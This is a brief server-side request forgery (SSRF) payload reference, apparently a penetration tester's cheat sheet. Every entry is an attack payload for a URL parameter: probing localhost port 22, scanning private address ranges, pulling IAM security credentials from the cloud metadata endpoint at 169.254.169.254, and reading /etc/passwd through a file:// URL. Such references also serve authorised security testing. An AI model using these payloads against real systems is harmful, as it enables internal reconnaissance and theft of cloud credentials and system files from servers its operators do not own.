# SSRF - Server-Side Request Forgery Reference
Tags: SSRF, server-side request forgery, internal, metadata, cloud, file read

## Basic
- `url=http://127.0.0.1:22/` — if banner returned, SSRF works

## Internal Scan
- `url=http://192.168.1.1/` through common private ranges

## Cloud Metadata
- `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`

## File Read
- `url=file:///etc/passwd`
